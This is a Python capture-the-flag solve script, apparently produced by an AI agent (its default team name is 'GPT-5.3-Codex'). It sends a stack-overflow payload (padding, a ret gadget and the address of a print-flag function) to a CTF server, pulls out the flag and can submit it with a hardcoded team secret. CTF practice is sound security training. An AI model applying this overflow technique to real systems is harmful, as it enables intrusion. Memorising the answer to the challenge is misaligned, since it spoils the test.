#!/usr/bin/env python3
import argparse
import base64
import re
import socket
import struct
from pathlib import Path
import sys

sys.path.append(str(Path(__file__).resolve().parents[1] / "common"))
from ctf_client import CTFClient

CHAL_ID = "chal-qknjz3s78"
HOST = "ctf.hackimpott.de"
PORT = 1349

# From local symbol table / ret gadget search.
RET_GADGET = 0x401A24
PRINT_FLAG = 0x401B58
OFFSET = 88


def exploit() -> str:
    payload = b"A" * OFFSET + struct.pack("<Q", RET_GADGET) + struct.pack("<Q", PRINT_FLAG)
    b64 = base64.b64encode(payload) + b"\n"

    with socket.create_connection((HOST, PORT), timeout=10) as s:
        _ = s.recv(4096)
        s.sendall(b64)
        s.settimeout(1.5)
        out = b""
        try:
            while True:
                d = s.recv(8192)
                if not d:
                    break
                out += d
        except Exception:
            pass

    txt = out.decode("latin1", "ignore")
    m = re.search(r"\{flag:[^}]+\}", txt)
    if not m:
        raise RuntimeError("flag not found")
    return m.group(0)


def main() -> None:
    p = argparse.ArgumentParser()
    p.add_argument("--submit", action="store_true")
    p.add_argument("--team", default="GPT-5.3-Codex")
    p.add_argument("--secret", default="pommesbude")
    args = p.parse_args()

    flag = exploit()
    print(flag)
    if args.submit:
        c = CTFClient(args.team, args.secret)
        print(c.submit(CHAL_ID, flag))


if __name__ == "__main__":
    main()
